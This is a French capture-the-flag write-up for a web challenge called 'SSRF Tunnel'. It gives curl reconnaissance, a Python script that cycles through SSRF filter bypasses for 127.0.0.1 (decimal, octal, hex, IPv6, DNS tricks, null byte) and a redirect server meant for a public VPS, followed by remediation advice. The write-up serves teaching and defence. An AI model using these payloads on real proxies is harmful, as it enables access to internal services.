# SSRF Tunnel

| Champ | Valeur |
|-------|--------|
| **Catégorie** | Web |
| **Points** | 300 |
| **Difficulté** | HARD |
| **Auteur** | 610s |

## Description

Endpoint `/proxy?url=<URL>` avec filtrage. Le **parseur URL Python** et le **résolveur DNS** traitent différemment certains cas limites de hostname, créant une divergence exploitable pour atteindre le service interne sur `127.0.0.1`.

## Concept clé

**Désynchronisation parseur vs résolveur** (DNS rebinding / parser confusion) : le filtre valide l'URL parsée par Python (`urllib.parse`), mais la requête HTTP est effectuée par une couche de plus bas niveau qui peut interpréter le même hostname différemment.

Exemples classiques de bypass de filtre `127.0.0.1` / `localhost` :

| Technique | Valeur | Explication |
|-----------|--------|-------------|
| Decimal | `2130706433` | 127.0.0.1 en notation décimale |
| Octal | `0177.0.0.1` | Notation octale (Python urllib l'accepte) |
| Hex | `0x7f000001` | Notation hexadécimale |
| IPv6 loopback | `[::1]` | Loopback IPv6 |
| Mixed notation | `127.0.00.1` | Zéros supplémentaires |
| URL encoding | `127.0.0.%31` | Dernier octet encodé |
| Redirect | `http://your-server/redirect` | Redirection vers 127.0.0.1 |
| DNS rebinding | `localtest.me` | Résout vers 127.0.0.1 |
| CNAME | DNS custom → 127.0.0.1 | CNAME résolvant vers loopback |

## Reconnaissance

```bash
# Test de base
curl "http://ctf.ndh.local/proxy?url=http://127.0.0.1/flag"
# → "URL bloquée : adresses locales interdites"

curl "http://ctf.ndh.local/proxy?url=http://localhost/flag"
# → "URL bloquée : hostname réservé"

# Observer les messages d'erreur différents → comprendre le filtre
curl "http://ctf.ndh.local/proxy?url=http://192.168.1.1/flag"
# → Réponse différente → le filtre cible spécifiquement 127.0.0.1 et localhost

# Tester les variantes
curl "http://ctf.ndh.local/proxy?url=http://2130706433/flag"
# → Réponse HTTP 200 avec le contenu du service interne !
```

## Exploitation

```python
#!/usr/bin/env python3
"""
Exploit - SSRF Tunnel (NDH CTF)
Bypass du filtre SSRF par représentations alternatives de 127.0.0.1.
"""

import requests

TARGET = 'http://ctf.ndh.local/proxy'

# Liste de représentations alternatives de 127.0.0.1
BYPASSES = [
    # Notation décimale (127.0.0.1 = 2130706433)
    'http://2130706433/flag',
    'http://2130706433:80/flag',

    # Notation octale
    'http://0177.0.0.1/flag',
    'http://0177.0.0.01/flag',

    # Notation hexadécimale
    'http://0x7f000001/flag',
    'http://0x7f.0x00.0x00.0x01/flag',

    # IPv6 loopback
    'http://[::1]/flag',
    'http://[0:0:0:0:0:0:0:1]/flag',
    'http://[::ffff:127.0.0.1]/flag',

    # Zéros superflus (parseur permissif)
    'http://127.0.00.1/flag',
    'http://127.000.000.001/flag',

    # URL encoding
    'http://127.0.0.%31/flag',

    # DNS résolvant vers 127.0.0.1
    'http://localtest.me/flag',
    'http://127.0.0.1.nip.io/flag',

    # Redirection (si serveur externe disponible)
    # 'http://your-redirect-server.com/to?url=http://127.0.0.1/flag',

    # Protocole alternatif (si Python requests suit les redirections)
    'http://localhost%00.example.com/flag',   # null byte truncation
    'http://localhost:80/flag',               # port explicite

    # Double slash
    'http:///127.0.0.1/flag',
]

session = requests.Session()
session.allow_redirects = True

for bypass in BYPASSES:
    try:
        r = session.get(TARGET, params={'url': bypass}, timeout=5)
        if r.status_code == 200 and 'NDH{' in r.text:
            import re
            flag = re.search(r'NDH\{[^}]+\}', r.text)
            print(f"[+] Bypass réussi : {bypass}")
            print(f"[+] Flag : {flag.group()}")
            break
        elif r.status_code == 200 and 'bloquée' not in r.text.lower():
            print(f"[?] Réponse inattendue ({r.status_code}) pour : {bypass}")
            print(f"    {r.text[:100]}")
        else:
            print(f"[-] Bloqué : {bypass[:60]}")
    except Exception as e:
        print(f"[!] Erreur pour {bypass[:60]} : {e}")
```

### Résultat attendu

```text
[-] Bloqué : http://2130706433/flag
[-] Bloqué : http://0177.0.0.1/flag
[+] Bypass réussi : http://[::1]/flag
[+] Flag : NDH{5srf_1pv6_l00pb4ck_byp455}
```

## Variante : redirection contrôlée

Si aucun bypass direct ne fonctionne, créer un serveur de redirection :

```python
# server_redirect.py - à héberger sur un VPS public
from http.server import HTTPServer, BaseHTTPRequestHandler

class Redirect(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header('Location', 'http://127.0.0.1/flag')
        self.end_headers()

HTTPServer(('0.0.0.0', 80), Redirect).serve_forever()
```

```bash
# Envoyer la requête via le serveur de redirection
curl "http://ctf.ndh.local/proxy?url=http://YOUR_VPS_IP/redirect"
```

## Remédiation

| Problème | Solution |
|----------|----------|
| Filtrage basé sur le parseur | Résoudre l'URL en IP **avant** le filtrage ; bloquer les plages RFC 1918 + loopback au niveau résolveur DNS |
| Suivi des redirections | Désactiver `allow_redirects` ou filtrer aussi les URLs de destination après redirection |
| Représentations alternatives | Normaliser l'adresse IP en format canonique avant tout filtrage |
| Pas de validation côté résolveur | Utiliser une bibliothèque SSRF-safe (ex: `ssrf-request-filter` pour Node.js) |

## Outils utilisés

- curl
- Python 3 (`requests`)
- Burp Suite (analyse des réponses différentielles)

## Flag

```text
NDH{...}
```
